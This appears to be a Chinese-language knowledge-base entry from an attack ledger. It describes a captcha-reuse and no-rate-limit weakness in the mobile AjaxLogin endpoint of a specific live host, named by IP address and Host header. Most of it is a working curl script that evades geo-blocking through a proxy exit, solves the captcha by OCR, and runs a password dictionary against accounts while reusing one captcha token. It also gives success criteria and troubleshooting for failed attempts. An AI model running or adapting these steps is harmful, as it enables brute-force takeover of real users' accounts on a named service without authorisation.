# 移动端 /Mobile/Member/AjaxLogin —— tokenSID 图码不消费 + 失败零频控

## 1. 指纹与入口

```
GET  /Mobile/Member/Login    -> 200 / ≈6780B，含 name="account"      # 移动端登录页（≠ PC /Member/Login）
GET  /Free/VCode             -> 200 / ≈1749B / image/jpeg，Set-Cookie: tokenSID=<REDACTED>
POST /Mobile/Member/AjaxLogin-> 200 / 49B / {"State":-1,"Msg":"用户名或密码不正确!"}
```

本实例：`https://194.29.187.202` + `Host: 6434046576-xy5.mm555.co`（同 Host 存在多源站/多构建，先认页再打）。

## 2. 前置条件

1. 一条**未进 geo 封禁桶**的出口：实测 `103.182.22.244:9000` 可用；
   已被封的出口（如 `127.0.0.1:17928`）对同端点回 `403 / 11591「访问地区受限」`。
2. URL 用 **IP 字面量** + `Host: 6434046576-xy5.mm555.co`，`-k` 忽略证书。
3. 代理用 `socks5://`，**不要 `socks5h://`**（远端解析会落到错误源站）。
4. 零凭据；只需取一次图码。请求并发恒 1、间隔 ≥1.8s。

## 3. 复现步骤

```bash
IP=194.29.187.202
HOST=6434046576-xy5.mm555.co
JAR=$(mktemp); VC=$(mktemp)

# 0) 认通道
curl -sk --proxy socks5://<CLEAN_EXIT> --resolve "$HOST:443:$IP" \
  "https://$HOST/Mobile/Member/Login" -o login.html \
  -w 'meta: %{http_code} %{size_download}\n'
grep -o 'name="account"' login.html      # 期望 200 / ≈6780B 且命中

# 1) 取码（必须保留 cookie jar）
curl -sk --proxy socks5://<CLEAN_EXIT> --resolve "$HOST:443:$IP" \
  "https://$HOST/Free/VCode?_=$(date +%s%N)" \
  -c "$JAR" -b "$JAR" -D vc.hdr -o "$VC" \
  -w 'meta: %{http_code} %{size_download} %{content_type}\n'
grep -i 'set-cookie: tokenSID' vc.hdr   # 期望 200 / image/jpeg / ≈1749B

CODE=$(python -c "import ddddocr,sys;print(''.join(c for c in ddddocr.DdddOcr(show_ad=False).classification(open(sys.argv[1],'rb').read()) if c.isdigit())[:4])" "$VC")
echo "code=$CODE"

# 2) oracle 基线
curl -sk --proxy socks5://<CLEAN_EXIT> --resolve "$HOST:443:$IP" \
  "https://$HOST/Mobile/Member/AjaxLogin" \
  -b "$JAR" -H 'Content-Type: application/x-www-form-urlencoded; charset=UTF-8' \
  --data "account=zz9nx-nonexist9f3a&password=Zz9%21Wrong_Artx9&code=$CODE&mfaCode=" \
  -o r1.bin -w 'meta: %{http_code} %{size_download}\n'
sha1sum r1.bin; cat r1.bin
# 期望 200 / 49B / SHA1 FE28B8A1DC5CE6F26CAAC02E81B2FF2D89EF9B08
#      {"State":-1,"Msg":"用户名或密码不正确!"}

# 3) 复用同一 tokenSID + 同一 code 跑字典：只换 account / password
curl -sk --proxy socks5://<CLEAN_EXIT> --resolve "$HOST:443:$IP" \
  "https://$HOST/Mobile/Member/AjaxLogin" \
  -b "$JAR" -H 'Content-Type: application/x-www-form-urlencoded; charset=UTF-8' \
  --data "account=<USER>&password=<PASS>&code=$CODE&mfaCode=" \
  -o rN.bin -w 'meta: %{http_code} %{size_download}\n'
# 节奏：并发 1、≥1.8s/发；成功信号：不再是 49B/State=-1
```

注意本通道的字段名是 **`mfaCode`**（驼峰），不是 PC 通道的 `mfacode`；口令为明文表单字段（本实例未见 RSA 前端口令加密）。

## 4. 判据（三条同时成立）

1. 同一 `tokenSID` + 同一 `code` 连续多发，每次都仍是
   `200 / 49B / SHA1 FE28B8A1DC5CE6F26CAAC02E81B2FF2D89EF9B08 / State=-1 / Msg=用户名或密码不正确!`；
2. 零次「请输入正确的验证码」⇒ 图码校验通过后**未被消费**；
3. 零 `403` / `11590` / `11591` / 锁定文案 ⇒ **无失败计数上限**（按 IP 也没有，除 geo 桶）。

实测：同一 `tokenSID=775dd1f8…` + 同一 `code=1626` 承载约 30 个不同账号、43 条提交（含重试），
全部 49B/FE28B8A1，零 captcha-wrong、零 403/11590/11591、零锁定；自 batch 1 至 21 从未重取图码。

## 5. 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 48B / `State=5`「请输入正确的验证码」 | 漏带 tokenSID、cookie jar 被新 Session 覆盖、code 与图不对应或已过期 → 重取一张，严格同一 jar |
| `403 / 11591`「访问地区受限」 | 出口进了 geo 封禁桶 → 换 clean exit（本实例 103.182.22.244:9000 可用） |
| `200 / 0B` 或落到别站 | Host/SNI 不对，或用了 `socks5h://` 远端解析打到别的源站 |
| 49B 但偶尔 48B | 多进程/多连接共用了不同 cookie jar，或 code 被别的请求消费（并发必须为 1） |
| 一直 49B 猜不中 | 正常，本弱点只证明通道无上限，不保证口令命中 |

## 6. 与相邻条目的分工

- **KB 733**：PC 通道 `7623B /Member/AjaxLogin`，回 `60B / SHA1 6C956B7B…`；与本条是**不同端点**，判据不能混用。
- **KB 593**：7357B 移动端**非 Ajax 表单** `/Mobile/Member/Login`（不触发按账号限流），与本条 Ajax 通道不同。
- **KB 726**：7747B 管理员登录，MFA 门在口令比对之前（43B/44B），属另一构建。

## 7. 纪律

- 只做最小验证（一枚图码、有限条数），不批量刷真实账号；发现 403 立即换出口停手。
- 台账记录 `status / len / SHA1 / State / tokenSID / code`，便于逐字节比对。